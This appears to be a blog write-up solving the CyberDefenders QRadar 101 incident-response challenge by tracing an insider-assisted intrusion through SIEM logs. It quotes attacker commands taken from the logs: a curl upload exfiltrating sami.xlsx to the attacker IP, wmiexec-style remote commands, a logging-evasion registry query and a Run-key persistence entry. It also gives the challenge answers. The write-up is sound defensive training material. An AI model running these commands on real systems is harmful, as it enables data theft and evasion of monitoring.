# Cyber Defenders Incident Response QRadar 101 Challenge 
In today’s digital world, cyberattacks have become increasingly prevalent and sophisticated, making it crucial for organizations to have effective incident response plans and tools in place.
As a learner and practitioner of cybersecurity, The investigation recently solved the QRadar 101 Challenge from CyberDefenders, a platform designed to help individuals practice their blue team skills and enhance their knowledge. With limited experience in QRadar SIEM, this was the perfect platform for me to explore and expand my knowledge.
The scenario provided on the platform was based on a financial company that had been compromised, with the company suspecting that an insider may have helped the attacker gain access. The dataset provided for investigation included Sysmon, Powershell, Windows Eventlog, Suricata IDS, and Zeek logs, task was to identify the compromised systems, look for evidence of insider involvement, identify the attacker’s TTPs, correlate data from multiple log sources.
Throughout this writeup, The investigation will share my experience and thought process as The investigation worked through the scenario and solved the challenges presented on Cyberdefenders.org. By doing so, The investigation hope to provide insight into the incident response process. So let’s get started.
Question 1: How many log sources available?
The investigation logged into QRadar and navigated to the Admin section. From there, The investigation clicked on “Data Sources” and then “Log Sources”. This brought me to a page that listed all of the log sources that are currently configured in QRadar.
To answer the question, “How many log sources are available?”, The investigation looked at the bottom of the Log Sources page and it displayed the total number of log sources where it showed that there were 15 log sources configured in QRadar 101 Challenge.

Question 2: What is the IDS software used to monitor the network?
This became easy as it is already mentioned on the challenge details, further this can be verified by checking the log sources in the QRadar interface
So, the answer is Suricata, which was mentioned in the challenge details and can be verified by checking the log sources in QRadar.

Question 3: What is the domain name used in the network?
The investigation navigated to the Log Activity section and filtered the results by Event ID 4624, which logs successful attempts at logging on to a local computer and provides information about the account name, account domain, and host name used in the network.
Upon analyzing the log events, The investigation found that the domain name used in the network is “hackdefend.local”. The investigation saw that the value displayed was “hackdefend.local”. Additionally, in the same log events, The investigation saw that the host name used in the network was “HD-FIN-03.hackdefend.local”.
Based on this analysis, it can be concluded that the domain name used in the network is “hackdefend.local”.
Press enter or click to view image in full size

Question 4 Multiple IPs were communicating with the malicious server. One of them ends with “20”. Provide the full IP.
To answer this question, The investigation simply removed the previous filter of Event ID 4624. Then, The investigation changed the display from “Default” to “Source IP” from the drop-down menu. By doing so, The investigation could see a overview with a clear picture list of source IP’s. Among them, only one IP address ended with “20”, which is 192.168.20.20, and that is our answer.
Press enter or click to view image in full size

Question 5 What is the SID of the most frequent alert rule in the dataset?
To answer question 5, The investigation used the filter “Rule SID is not N/A” in the Log Activity tab to view and analyze the logs. The investigation found that there were 109 logs that matched the filter, and further analysis showed that 72 of them had a Rule SID of 2027865. Therefore, the SID of the most frequent alert rule in the dataset is 2027865.
By analyzing the log data and identifying the most frequent alert rule SID, The investigation gained insights into the types of security threats that are most common in the dataset, in this case it was
ET INFO Observed DNS Query to .cloud TLD” which could be useful in our further analysis.
Press enter or click to view image in full size

Question 6 What is the attacker’s IP address?
To answer question 6, The investigation navigated to the Offense tab in QRadar and found an offense with the description “Excessive Firewall Denies Between Hosts containing Firewall — Deny to multiple internal source IP”. The source IP address associated with this offense is 192.20.80.25, which is the attacker’s IP address.
Offenses in QRadar are used to group related events and alerts into a single incident, allowing security analysts to more easily identify and respond to potential security threats. Offenses are triggered when one or more rules are violated, and they can be configured with various severity levels and response actions depending on the nature and severity of the threat.
In this case, the offense was triggered by a series of excessive firewall denies between hosts, which suggests that an attacker was attempting to gain unauthorized access to internal resources. By identifying the source IP address associated with the offense, the analysis can further dig into it, which the analysis will cover ahead, For this question, The attacker IP is indeed 192.20.80.25.
Press enter or click to view image in full size

Question 7 The attacker was searching for data belonging to one of the company’s projects, can you find the name of the project?
To find the name of the project that the attacker was searching for, The investigation started by filtering through the attacker IP 192.20.85.20 to see if there were any relevant events, but unfortunately, The investigation didn’t find much. Then, The investigation focused on filtering the Sysmon logs for specific process names or paths that are known to be commonly used to access files, such as explorer.exe or cmd.exe. However, this approach didn’t yield any results either.
Next, The investigation decided to filter the logs based on specific criteria to narrow down my search. The investigation analyzed the logs comprehensively and looked for any patterns or anomalies that may indicate suspicious activity related to the project. Eventually, The investigation added the filter “Payload matches regular expression” to search for any references to the project. This led me to find a PowerShell script with the command “Get-ChildItem -Path C:\Users\nour.HACKDEFEND -Filter project48”, which gave me the name of the project.
So, the name of the project that the attacker was searching for is “project48”.
Press enter or click to view image in full size

Question 8 What is the IP address of the first infected machine?
While investigating the incident, The investigation navigated to the Log Activity tab changed the Display to High Level Category. This allowed me to see the overall categories of events that were being monitored under this category. From there, The investigation focused on the first column of the High Level Category, which is Suspicious Activity. Suspicious Activity is a category which includes events that may indicate potentially malicious behavior, such as network scans, port scans, and attempts to exploit vulnerabilities. The investigation arranged the timestamp in ascending order so that The investigation could see the first IP address that was targeted or the first IP on which the attempt was made or alert was triggered. In this case, it was 192.168.10.15, which is the answer to the question.
Press enter or click to view image in full size

Question 9 What is the username of the infected employee using 192.168.10.15?
To answer this question, The investigation navigated to the Log Activity and filtered by the IP address 192.168.10.15. This allowed me to see all the events related to that specific IP address. Then, The investigation simply looked for the username associated with the events and found that it was “nour”. It was a straightforward process as the analysis already knew the IP address and just needed to filter the events accordingly.
Question10 Hackers do not like logging, what logging was the attacker checking to see if enabled?
Indeed, The attackers do not like logging, well The investigation was actually stucked in this question, first i did tried to filter using some powershell commandline such as one common approach that attacker may have used is to check if Script block logging is running. From our previous analysis, the analysis do know that Pipeline Command Execution Logging is enabled (“The analysis can see that while searching for the project Name”). Let’s first filter the event ID 800 for Pipleline command execution analysis, and further digging into it, the analysis can see “Get-Process | Where-Object { $_.ProcessName -eq “Sysmon” }”, which suggested that the attacker may have been checking if Sysmon was running on the system. Since Sysmon can monitor system activity and potentially detect the attacker’s actions, it makes sense that the attacker would want to check if it was running.
Press enter or click to view image in full size

Unfortunately this was not the right answer, nevertheless the analysis did get some valuable information. The investigation started filtering out of some event for scriptblocking, The investigation simply used the filter “Payload Matches Regular Expression is ScriptBlock “ and there was only one event, further looking into commandline “cmd.exe /Q /c reg query HKLM\Software\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging 1> \\127.0.0.1\ADMIN$\__1604913874.5822518 2>&1”
Press enter or click to view image in full size

Voilaa, The command checks the system registry to see if the “ScriptBlockLogging” policy key exists under the “HKLM\Software\Policies\Microsoft\Windows\PowerShell” key. If the key exists, it means that script block logging is enabled on the system. If it does not exist, it means that script block logging is not enabled. Script block logging in PowerShell logging feature that records the input and output of each command or script block that is executed in PowerShell. The command redirects the output of the registry query to a file named “__1604913874.5822518” on the ADMIN$ share of the local machine (127.0.0.1), which is typically used for administrative purposes. This allows the attacker to capture the results of the query and use them for further exploitation or exfiltration.
Based on this information, it is clear that the attacker was trying to avoid logging and was specifically looking for whether script block logging was enabled on the system. Therefore, it can be concluded that the attacker was trying to determine if PowerShell logging was enabled on the compromised system, in order to avoid being detected through their PowerShell activity.
Question 11 Name of the second system the attacker targeted to cover up the employee?
As per our Analysis from the question 8, the analysis had arranged the timestamp in ascending order allowed to identify the first IP address that was targeted, and it turned out to be 192.168.10.15.
The investigation noticed that another system had been targeted as well. The second IP address was 192.168.13.11, and the system name associated with it was MGNT-01 which is the answer for this question.
Question 12 When was the first malicious connection to the domain controller (log start time - hh:mm:ss)?
The investigation started my hunting by filtering the logs for the process that was using a network connection to the IP of domain controller, which is 192.168.20.20, The investigation came across a suspicious activity that caught my attention. Notepad.exe, a legitimate Windows process, was found to be making a network connection to domain controller. This activity is clearly unusual for Notepad.exe to establish a connection with domain controller. Upon further investigation, The investigation have identified that the first malicious connection to domain controller occurred at timestamp 11:14:10.
Press enter or click to view image in full size

Question 13 What is the md5 hash of the malicious file?
To hunt for md5 hash of the malicious files, The investigation started my hunting by adding filter “Payload Contains is hash” which yielded several hits. The investigation came across a document named “important_instructions.docx” and md5 hash of that file is our answer. From this question, the analysis can get some clear picture of initial chain of infection, which could be useful in our further analysis.
Press enter or click to view image in full size

Question14 What is the MITRE persistence technique ID used by the attacker?
Up until this point, the analysis have seen a number of registry events when looking for the indicator, but the analysis have never really dug into them, so now would be the ideal opportunity for us to do so and discover the registry events as they take great place for the attacker for Persistent The analysis have Sysmon logs, so let’s filter for Registry Events i.e., Event ID, 12, 13 and 14. Quick analysis into the hit, the analysis can see some interesting stuff.
Press enter or click to view image in full size

“HKU.DEFAULT\Software\Microsoft\Windows\CurrentVersion\Run\SsGHOMcjsj” This is a registry key that points to a value stored in the Windows Registry. Specifically, it points to a value named “SsGHOMcjsj” under the “Run” key for the “.DEFAULT” user profile. The “Run” key in the registry is used to automatically start programs when the user logs on to the system.
So coming back to question, “T1547.001 Registry Run Keys / Startup Folder”, This technique involves the creation of a Registry Run key to establish persistence on the compromised system. The target object of this command is the “HKU.DEFAULT\Software\Microsoft\Windows\CurrentVersion\Run\SsGHOMcjsj” Registry key, which is used to execute the script every time the system boots up.
Question 15 What protocol is used to perform host discovery?
To identify protocol used to perform host discovery scan, let’s start hunting by filtering the IP of first compromised Machine which is 192.168.10.15 and filter log source to zeek or suricata just to check if the analysis can find some scanning traffic.
The analysis can see some events which seems to be scanning traffic.
Press enter or click to view image in full size

Further let’s look into it,
Press enter or click to view image in full size

and there it is protocol, ICMP.
Question 16 What is the email service used by the company?(one word)
The analysis couldn’t find anything in the logs to help us figure out which email services were being used, so what came to my mind was how the user downloaded the malicious documents. Of course, the analysis could see that they were downloaded using Firefox, but what The investigation mean is what led the user to do so. , The investigation started my focus to search for HTTPS traffic on port 443. The analysis found our solution after examining https://viewdns.info and most of the IP’s belong to Microsoft, so the obvious answer is office365.
Question 17 What is the name of the malicious file used for the initial infection?
From the question 13, it seems to be the initial chain of infections seems to be from malicious which is important_instructions.docx and indeed it is.
Question 18 What is the name of the new account added by the attacker?
Well, this one if very easy, the analysis can simply filter to event ID 4720 for the event of “User Create” and there was only one event of 4720 so there it is, rambo.
Press enter or click to view image in full size

Question 19 What is the PID of the process that performed injection?
Well, Let’s talk a little bit about DLL Injection with CreateRemoteThread Function, Basically There are Six API’s involved for this process i.e., OpenProcess, VirtualAllocEx, WriteProcessMemory, GetProcAddress and CreateRemoteThread, However the analysis are not gonna talk about all the API’s one by one but the analysis are interested in CreateRemoteThread function, This function creates a new thread in the address space of a target process and executes a specified function in that thread. This is the one of the most used technique by malware to inject code and hide in other processes, and with Sysmon The analysis can hunt for event ID 8 which is CreateRemoteThread,
So Let’s quickly look for event ID 8, and the analysis got 11 hits
Press enter or click to view image in full size

But the analysis are interested to look into the first infected PC i.e., 192.168.10.15
Press enter or click to view image in full size

Here, the analysis can see that FSETPBEUsIek.exe has create thread in the process notepad.exe using the Windows APThe investigation function “CreateRemoteThread”. This function allows a process to start a new thread in a different process and execute code within the context of that process. i.e., notepad.exe, and PID is 7384 which is the answer of our question.
Question 20 What is the name of the tool used for lateral movement?
Well, The investigation was stuck in this questions for a long time and The investigation started looking for some interesting Process and Commandline, and after a long analysis and filtering, The investigation came across some interesting Commandline to look for i.e., “cmd.exe /Q /c dir /s/b 1> \\127.0.0.1\ADMIN$\__1604917981.0572538 2>&1”
Press enter or click to view image in full size

A quick search on google revealed wmiexec uses the following format as a template for executing commands: cmd.exe /Q /c 1> \\127.0.0.1\ADMIN$\ 2>&1. Wmiexec allows a threat actor to execute commands on a remote system and/or establish a semi-interactive shell on a remote host. A detail analysis along with the hunting guide is provided into the link below.
So with this reference, the analysis can say with very high confidence, the tools used for lateral movement is wmiexec.py.
Question 21 Attacker exfiltrated one file, what is the name of the tool used for exfiltration?
The investigation started my hunting by filter the attacker IP 192.20.80.25 and used the filter “Payload Matches Regular Expression is 192.20.80.25” and eventID 1 to hunt for suspicious Process and Commandline that attacker may have used. And the analysis got only 1 hit, let’’s dive into it.
Press enter or click to view image in full size

And as the analysis can see from Commandline “cmd.exe /Q /c curl -X PUT — upload-file sami.xlsx http://192.20.80.25:8000 1> \\127.0.0.1\ADMIN$\__1604917392.4554174 2>&1” which clearly indicates that attacker is uploading sami.xlsx to the potentially attacker controlled server controlled using curl, which is the answer for our question.
Question 22. Who is the other legitimate domain admin other than the administrator?
The investigation have filter the EventID to 4672 and change the display to Users, to view the list of usernames.

And from the list, the analysis can see that other legtimate domain admin other than administrator is adam.
Question 23 The attacker used the host discovery technique to know how many hosts available in a certain network, what is the network the hacker scanned from the host IP 1 to 30?
Well, From the Question 15, it’s clear that IP 192.168.10.15 is Scanning 192.168.20.0 network.
Question 24 What is the name of the employee who hired the attacker?
From the Question 21, the analysis can see that attacker is uploading sami.xlxs file which seems to be the name of insider, and indeed the analysis are right.
Conclusion
The QRadar 101 Challenge is an excellent opportunity for anyone looking to learn and put their blue team incident response skills. The task gives participants practical experience detecting and responding to various security incidents using IBM’s QRadar Security Information and Event Management (SIEM).
Anyone looking to learn and put their blue team incident response skills into practice could take advantage of the QRadar 101 Challenge. The challenge helps to test individual skills in detecting and responding to security incidents using IBM’s QRadar Security Information and Event Management (SIEM). A wide range of module, such as log source management, offense management and incident investigation, are covered under the challenge. With a variety of scenarios suited to various skill levels and areas of interest, individual can work at their own pace.
Individual can obtain useful experience and knowledge that they can use in practical scenarios by completing the QRadar 101 Challenge.
